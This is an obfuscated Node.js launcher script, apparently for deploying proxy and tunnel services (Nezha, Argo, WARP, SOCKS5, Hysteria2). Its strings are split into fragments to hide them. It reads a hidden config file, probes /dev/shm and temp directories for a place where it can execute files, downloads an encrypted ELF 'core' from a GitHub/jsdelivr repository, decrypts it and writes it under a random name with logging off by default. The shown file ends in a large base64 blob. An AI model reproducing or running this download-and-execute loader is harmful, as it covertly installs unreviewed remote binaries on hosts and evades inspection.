#!/usr/bin/env node
const C = {
  v01: '11111111-1111-1111-1111-111111111111',
  v02: 'true',
  v06: '1.2.3.4',
  v07: '0',
  v08: '300',
  v09: 'false',
  v98: '',
  v99: 'web'
}
;('use strict')
const fs = require('fs'),
  http = require('http'),
  path = require('path'),
  { spawn, execFileSync } = require('child_process'),
  _M = {
    v01: ['UU', 'ID'].join(''),
    v02: ['DISA', 'BLE_', 'NZ'].join(''),
    v06: ['NOD', 'E_H', 'OST'].join(''),
    v07: ['CPU', '_LI', 'MIT'].join(''),
    v08: ['LIMI', 'T_TI', 'ME'].join(''),
    v09: ['SHO', 'W_L', 'OG'].join(''),
    v98: ['APP', '_PA', 'TH'].join(''),
    v99: ['APP', '_NA', 'ME'].join('')
  },
  CONFIG = {
    [['WEB', '_PO', 'RT'].join('')]: '',
    [['SUB', '_PA', 'TH'].join('')]: '',
    [['S5_', 'POR', 'T'].join('')]: '',
    [['HY2', '_PO', 'RT'].join('')]: '',
    [['CAC', 'HE_', 'DIR'].join('')]: '',
    [['CO', 'RE'].join('')]: ''
  }
for (const [e, t] of Object.entries(C)) _M[e] && (CONFIG[_M[e]] = t)
const _xFile = (() => {
  const e = {}
  let t = ''
  try {
    t = fs.readFileSync(path.join(__dirname, '.x'), 'utf8')
  } catch {
    return e
  }
  try {
    t = t.replace(/^\uFEFF/, '')
    const n = t.replace(/\s+/g, '')
    if (!/(^|\n)\s*(?:export\s+)?[A-Za-z_][A-Za-z0-9_]*\s*=/.test(t) && /^[A-Za-z0-9+/_-]+={0,2}$/.test(n)) {
      const r = Buffer.from(n.replace(/-/g, '+').replace(/_/g, '/'), 'base64').toString('utf8')
      ;/(^|\n)\s*[A-Za-z_][A-Za-z0-9_]*\s*=/.test(r) && (t = r)
    }
    for (const r of t.split(/\r?\n/)) {
      const o = r.trim()
      if (!o || o.startsWith('#')) continue
      const i = o.match(/^(?:export\s+)?([A-Za-z_][A-Za-z0-9_]*)\s*=\s*(.*)$/)
      if (!i) continue
      let s = i[2].trim()
      s.length >= 2 && ((s[0] === '"' && s.endsWith('"')) || (s[0] === "'" && s.endsWith("'"))) && (s = s.slice(1, -1))
      const a = i[1].toUpperCase()
      ;(s !== '' ||
        [
          ['BOT', '_TO', 'KEN'].join(''),
          ['CHA', 'T_I', 'D'].join(''),
          ['NEZH', 'A_SE', 'RVER'].join(''),
          ['NEZ', 'HA_', 'KEY'].join(''),
          ['WARP_P', 'RIVATE', '_KEY'].join('')
        ].includes(a)) &&
        (e[a] = s)
    }
  } catch {
    return {}
  }
  return e
})()
for (const [e, t] of Object.entries(_xFile)) CONFIG[e] = t
for (const e of Object.keys(CONFIG)) process.env[e] !== void 0 && process.env[e] !== '' && (CONFIG[e] = process.env[e])
for (const e of [
  ['UU', 'ID'].join(''),
  ['DISA', 'BLE_', 'NZ'].join(''),
  ['DISA', 'BLE_', 'ARGO'].join(''),
  ['ARG', 'O_A', 'UTH'].join(''),
  ['ARGO', '_DOM', 'AIN'].join(''),
  ['NOD', 'E_H', 'OST'].join(''),
  ['CPU', '_LI', 'MIT'].join(''),
  ['LIMI', 'T_TI', 'ME'].join(''),
  ['SHO', 'W_L', 'OG'].join(''),
  ['DISA', 'BLE_', 'WEB'].join(''),
  ['APP', '_PA', 'TH'].join(''),
  ['APP', '_NA', 'ME'].join(''),
  ['CO', 'RE'].join(''),
  ['PO', 'RT'].join(''),
  ['SERV', 'ER_P', 'ORT'].join(''),
  ['CLEA', 'R_CA', 'CHE'].join(''),
  ['SUB', '_PA', 'TH'].join(''),
  ['S5_', 'POR', 'T'].join(''),
  ['HY2', '_PO', 'RT'].join(''),
  ['CAC', 'HE_', 'DIR'].join('')
])
  process.env[e] !== void 0 && process.env[e] !== '' && (CONFIG[e] = process.env[e])
const _showLog = ['true', '1', 'yes', 'on'].includes(
  String(CONFIG[['SHO', 'W_L', 'OG'].join('')] || 'false')
    .trim()
    .toLowerCase()
)
function _log(...e) {
  _showLog && console.log(...e)
}
const _appName = String(CONFIG[['APP', '_NA', 'ME'].join('')] || '').trim(),
  _appSrc = String(process.env[['APP', '_NA', 'ME'].join('')] || '').trim()
    ? 'env'
    : String(_xFile[['APP', '_NA', 'ME'].join('')] || '').trim()
      ? 'x'
      : 'plain'
_appName.toLowerCase() === ['se', 'rv', 'er'].join('') && _appSrc === 'plain' && (console.error('ERROR: APP_NAME config error'), process.exit(2))
const _staticMode = _appName !== '' && _appName.toLowerCase() !== ['se', 'rv', 'er'].join(''),
  _PH = [
    ['11111111-111', '1-1111-1111-', '111111111111'].join(''),
    ['1111111111111111111111111111111111111111', '1111111111111111111111111111111111111111', '1111111111111111111111111111111111111111'].join(''),
    ['your.', 'domai', 'n.com'].join('')
  ],
  _selEarly = { 1: ['se', 'rv', 'ws'].join(''), 2: ['se', 'rv', 'sb'].join(''), 3: ['se', 'rv', 'xy'].join('') },
  _coreEarly = ['se', 'rv', 'ws'].join('')
for (const [e, t] of Object.entries(_M))
  if (!(e === 'v98' || e === 'v99' || _staticMode)) {
    if (
      e === 'v01' &&
      (_coreEarly === ['se', 'rv', 'ws'].join('') ||
        (!_coreEarly &&
          fs.existsSync(path.join(__dirname, ['se', 'rv', 'ws'].join(''))) &&
          !fs.existsSync(path.join(__dirname, ['se', 'rv', 'sb'].join(''))) &&
          !fs.existsSync(path.join(__dirname, ['se', 'rv', 'xy'].join('')))))
    ) {
      String(CONFIG[['UU', 'ID'].join('')] || '').trim() === _PH[0] && (CONFIG[['UU', 'ID'].join('')] = '')
      continue
    }
    ;((e === 'v04' || e === 'v05') &&
      (['true', '1', 'yes', 'on'].includes(
        String(CONFIG[['DISA', 'BLE_', 'ARGO'].join('')] || '')
          .trim()
          .toLowerCase()
      ) ||
        _coreEarly === ['se', 'rv', 'ws'].join(''))) ||
      (_PH.includes(String(CONFIG[t] || '').trim()) && (console.error('ERROR: config error: ' + e), process.exit(2)))
  }
const CANDIDATES = [['se', 'rv', 'ws'].join('')],
  here = __dirname,
  found = CANDIDATES.filter((e) => {
    try {
      return fs.statSync(path.join(here, e)).isFile()
    } catch {
      return !1
    }
  }),
  CORE = ['se', 'rv', 'ws'].join('')
let BIN_PATH = path.join(here, CORE)
process.chdir(here)
function _writeAllSync(e, t) {
  const n = Buffer.isBuffer(t) ? t : Buffer.from(t)
  let r = 0
  for (; r < n.length; ) {
    const o = fs.writeSync(e, n, r, n.length - r)
    if (o <= 0) throw new Error('short write')
    r += o
  }
}
function _writeExclusiveSync(e, t, n) {
  const r = fs.openSync(e, 'wx', n)
  try {
    ;(_writeAllSync(r, t), fs.fchmodSync(r, n))
  } catch (o) {
    try {
      fs.closeSync(r)
    } catch {}
    try {
      fs.unlinkSync(e)
    } catch {}
    throw o
  }
  fs.closeSync(r)
}
function probeExecDir(e) {
  try {
    fs.mkdirSync(e, { recursive: !0 })
  } catch {
    return !1
  }
  const t = path.join(e, `.exec-probe-${require('crypto').randomBytes(4).toString('hex')}.sh`)
  let n = !1
  try {
    return (
      _writeExclusiveSync(
        t,
        `#!/bin/sh
exit 0
`,
        493
      ),
      (n = !0),
      execFileSync(t, { stdio: 'ignore', timeout: 3e3 }),
      !0
    )
  } catch {
    return !1
  } finally {
    if (n)
      try {
        fs.unlinkSync(t)
      } catch {}
  }
}
function _cacheName() {
  const e = path.basename(String(CONFIG[['CAC', 'HE_', 'DIR'].join('')] || ['.c', 'ac', 'he'].join('')).trim())
  return e && e !== '.' && e !== '..' ? e : ['.c', 'ac', 'he'].join('')
}
function pickExecDir() {
  const e = _cacheName(),
    t = [
      here,
      process.cwd(),
      ['/va', 'r/t', 'mp'].join(''),
      process.env.TMPDIR,
      require('os').tmpdir(),
      '/tmp',
      ['/d', 'at', 'a'].join(''),
      process.env.HOME,
      '/dev/shm'
    ],
    n = new Set()
  for (const r of t) {
    if (!r) continue
    const o = path.join(r, e)
    if (!n.has(o) && (n.add(o), probeExecDir(o))) return o
  }
  return null
}
function _appPath() {
  const e = String(CONFIG[['APP', '_PA', 'TH'].join('')] || '').trim()
  return (e.length < 12 && (console.error('ERROR: APP_PATH config error'), process.exit(2)), e)
}
const _DAT = { servws: 'core/wsco.dat', servsb: 'core/sbco.dat', servxy: 'core/xyco.dat' },
  _CDN = 'https://cdn.jsdelivr.net/gh/srvxda/file-mark@',
  _RAW = 'https://raw.githubusercontent.com/srvxda/file-mark/',
  _VER_URL = _RAW + 'main/core/version.txt',
  _BASES = [_CDN + 'main/', _RAW + 'main/']
function _coreVersionInfo() {
  const { spawnSync: e } = require('child_process')
  let t = '',
    n = e('curl', ['-fsSL', '--connect-timeout', '4', '--max-time', '8', _VER_URL], { encoding: 'utf8', timeout: 1e4 })
  ;(n.status === 0 && n.stdout && (t = n.stdout),
    t ||
      ((n = e('wget', ['-qO-', '-T', '8', '-t', '1', _VER_URL], { encoding: 'utf8', timeout: 1e4 })), n.status === 0 && n.stdout && (t = n.stdout)),
    t ||
      ((n = e(
        process.execPath,
        [
          '-e',
          "const https=require('https'),http=require('http');const lib=process.argv[1].startsWith('https:')?https:http;const req=lib.get(process.argv[1],{headers:{'User-Agent':'node'}},res=>{if(res.statusCode!==200)process.exit(1);let d='';res.on('data',c=>{d+=c;if(d.length>1024)process.exit(1);});res.on('end',()=>process.stdout.write(d));});req.setTimeout(8000,()=>{req.destroy();process.exit(1);});req.on('error',()=>process.exit(1));",
          _VER_URL
        ],
        { encoding: 'utf8', timeout: 1e4 }
      )),
      n.status === 0 && n.stdout && (t = n.stdout)))
  const r = String(t || '').trim()
  return /^v[0-9]+\.[0-9]+(\.[0-9]+)?$/.test(r)
    ? { ver: r, bases: [_CDN + r + '/', _RAW + r + '/'] }
    : (console.error('[launcher] version pointer unavailable, using main branch core'), { ver: '', bases: _BASES })
}
function _coreBases() {
  return _coreVersionInfo().bases
}
function _staticDirs(e) {
  const t = []
  for (const n of [e, path.join(here, _cacheName())]) n && !t.includes(n) && t.push(n)
  return t
}
function _readStaticLines(e) {
  try {
    const t = fs.readFileSync(path.join(e, ['stat', 'ic.t', 'xt'].join('')), 'utf8').trim(),
      n = t
        .split(
          `
`
        )[0]
        .trim()
    return /^[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}$/.test(n)
      ? t
          .split(
            `
`
          )
          .map((r) => r.trim())
      : Buffer.from(t.replace(/\s+/g, ''), 'base64').toString('utf8').split(`
`)
  } catch {
    return null
  }
}
function _writeStaticLines(e, t) {
  fs.mkdirSync(e, { recursive: !0 })
  const n = path.join(e, 'static.txt.' + require('crypto').randomBytes(4).toString('hex') + '.tmp')
  ;(_writeExclusiveSync(
    n,
    Buffer.from(
      t.join(`
`)
    ).toString('base64'),
    384
  ),
    fs.renameSync(n, path.join(e, ['stat', 'ic.t', 'xt'].join(''))))
}
function _recordedCoreVersion(e, t) {
  for (const n of _staticDirs(t)) {
    const r = _readStaticLines(n)
    if (r)
      for (const o of r.slice(1)) {
        const i = o.match(/^core-version=(.*)$/)
        if (i && i[1].trim()) return i[1].trim()
      }
  }
  return ''
}
function _recordCoreVersion(e, t, n) {
  if (n)
    for (const r of _staticDirs(t))
      try {
        const i = (_readStaticLines(r) || ['']).filter((s, a) => a === 0 || !/^core-version=/.test(s))
        ;(i.push('core-version=' + n), _writeStaticLines(r, i))
        return
      } catch {}
}
function _decrypt(e) {
  if (!e || e.length < 49) throw new Error('core package too short')
  const t = require('crypto'),
    n = t.createHash('sha256').update(_appPath(), 'utf8').digest(),
    r = e.subarray(0, 16),
    o = e.subarray(16, 48),
    i = e.subarray(48),
    s = t.createHmac('sha256', n).update(r).update(i).digest()
  if (!t.timingSafeEqual(s, o)) throw new Error('integrity check failed')
  const a = Buffer.alloc(i.length)
  for (let c = 0, l = 0; c < i.length; c += 32, l++) {
    const u = Buffer.alloc(4)
    u.writeUInt32BE(l)
    const f = t.createHmac('sha256', n).update(r).update(u).digest()
    for (let d = 0; d < 32 && c + d < i.length; d++) a[c + d] = i[c + d] ^ f[d]
  }
  return require('zlib').gunzipSync(a, { maxOutputLength: 64 * 1024 * 1024 })
}
function _download(e, t) {
  const { spawnSync: n } = require('child_process')
  let r = n('curl', ['-fsSL', '--connect-timeout', '8', '--retry', '2', '--max-filesize', String(64 * 1024 * 1024), '-o', t, e], {
    stdio: 'ignore',
    timeout: 12e4
  })
  return r.status === 0 || ((r = n('wget', ['-q', '-T', '20', '-t', '2', '-O', t, e], { stdio: 'ignore', timeout: 12e4 })), r.status === 0)
    ? !0
    : ((r = n(
        process.execPath,
        [
          '-e',
          "const https=require('https'),fs=require('fs');https.get(process.argv[1],{headers:{'User-Agent':'node'}},res=>{if(res.statusCode>=300&&res.statusCode<400&&res.headers.location){https.get(res.headers.location,r2=>r2.pipe(fs.createWriteStream(process.argv[2])).on('finish',()=>process.exit(r2.statusCode===200?0:1)));return;}if(res.statusCode!==200)process.exit(1);res.pipe(fs.createWriteStream(process.argv[2])).on('finish',()=>process.exit(0));}).on('error',()=>process.exit(1));",
          e,
          t
        ],
        { stdio: 'ignore', timeout: 12e4 }
      )),
      r.status === 0)
}
function _validCore(e) {
  try {
    const t = fs.statSync(e)
    if (!t.isFile() || t.size < 4096 || t.size > 64 * 1024 * 1024) return !1
    const n = fs.openSync(e, 'r')
    try {
      const r = Buffer.alloc(4)
      return fs.readSync(n, r, 0, 4, 0) !== 4 ? !1 : r[0] === 127 && r[1] === 69 && r[2] === 76 && r[3] === 70
    } finally {
      fs.closeSync(n)
    }
  } catch {
    return !1
  }
}
function _randName(e) {
  const t = 'abcdefghijklmnopqrstuvwxyz0123456789'
  for (;;) {
    const n = require('crypto').randomBytes(6)
    let r = ''
    for (let o = 0; o < 6; o++) r += t[n[o] % 36]
    if (!fs.existsSync(path.join(e, r))) return r
  }
}
function _downloadCorePlain(e, t, n) {
  let r = null
  for (const o of n) {
    _log('[launcher] downloading core...')
    const i = path.join(t, `.dl-${require('crypto').randomBytes(4).toString('hex')}.tmp`)
    try {
      ;(fs.closeSync(fs.openSync(i, 'wx', 384)), (r = i))
    } catch {}
    if (r) {
      if (!_download(o + _DAT[e], r)) {
        try {
          fs.unlinkSync(r)
        } catch {}
        r = null
        continue
      }
      try {
        if (fs.statSync(r).size > 64 * 1024 * 1024) throw new Error('download too large')
        const a = _decrypt(fs.readFileSync(r))
        if (a.length < 4096 || a[0] !== 127 || a[1] !== 69 || a[2] !== 76 || a[3] !== 70) throw new Error('decrypted core is not a valid ELF')
        try {
          fs.unlinkSync(r)
        } catch {}
        return a
      } catch (s) {
        console.error('[launcher] decrypt failed: ' + s.message)
        try {
          fs.unlinkSync(r)
        } catch {}
        r = null
      }
    }
  }
  return null
}
function _replaceLocalCore(e, t) {
  let n = null
  try {
    const r = path.join(path.dirname(e), `.core-${require('crypto').randomBytes(4).toString('hex')}.tmp`)
    ;(_writeExclusiveSync(r, t, 493), (n = r), fs.renameSync(n, e))
    try {
      fs.chmodSync(e, 493)
    } catch {}
    return !0
  } catch {
    if (n)
      try {
        fs.unlinkSync(n)
      } catch {}
    return !1
  }
}
function ensureCore(e, t, n) {
  const r = path.join(here, e),
    o = t || (e === ['se', 'rv', 'ws'].join('') && fs.existsSync('/dev/shm') ? '/dev/shm' : here),
    i = path.join(o, e)
  let s = null
  for (const f of [r, i])
    if (fs.existsSync(f)) {
      if (_validCore(f)) {
        s = f
        break
      }
      console.error(`[launcher] existing core ${f} invalid, removing and re-downloading`)
      try {
        fs.unlinkSync(f)
      } catch {}
    }
  const a = String(CONFIG[['APP', '_PA', 'TH'].join('')] || '').trim().length >= 12
  if (s && !a) return { path: s, downloaded: !1, plain: e === ['se', 'rv', 'ws'].join('') ? fs.readFileSync(s) : null }
  if (!_DAT[e]) {
    if ((console.error('ERROR: CORE config error'), n)) return null
    process.exit(1)
  }
  _appPath()
  const c = _coreVersionInfo()
  if (s) {
    if (!c.ver || _recordedCoreVersion(e, t) === c.ver)
      return { path: s, downloaded: !1, plain: e === ['se', 'rv', 'ws'].join('') ? fs.readFileSync(s) : null }
    const f = _downloadCorePlain(e, o, c.bases)
    if (!f)
      return (
        console.error('[launcher] core update failed, using local core'),
        { path: s, downloaded: !1, plain: e === ['se', 'rv', 'ws'].join('') ? fs.readFileSync(s) : null }
      )
    if (_replaceLocalCore(r, f))
      return (
        _recordCoreVersion(e, t, c.ver),
        _log('[launcher] core updated to ' + c.ver),
        { path: r, downloaded: !1, plain: e === ['se', 'rv', 'ws'].join('') ? f : null }
      )
    if (e === ['se', 'rv', 'ws'].join('')) return { path: s, downloaded: !1, plain: f }
    let d = null
    try {
      const p = path.join(o, _randName(o))
      ;(_writeExclusiveSync(p, f, 493), (d = p))
    } catch {}
    return d ? { path: d, downloaded: !0 } : { path: s, downloaded: !1, plain: null }
  }
  const l = _downloadCorePlain(e, o, c.bases)
  if (!l) {
    if ((console.error('ERROR: core download failed'), n)) return null
    process.exit(1)
  }
  if ((_recordCoreVersion(e, t, c.ver), e === ['se', 'rv', 'ws'].join('')))
    return (_log('[launcher] core ready'), { path: r, downloaded: !0, plain: l })
  let u = null
  try {
    const f = path.join(o, _randName(o))
    ;(_writeExclusiveSync(f, l, 493), (u = f))
  } catch {}
  if (!u) {
    if ((console.error('ERROR: core download failed'), n)) return null
    process.exit(1)
  }
  return (_log('[launcher] core ready'), { path: u, downloaded: !0 })
}
const _HTML =
  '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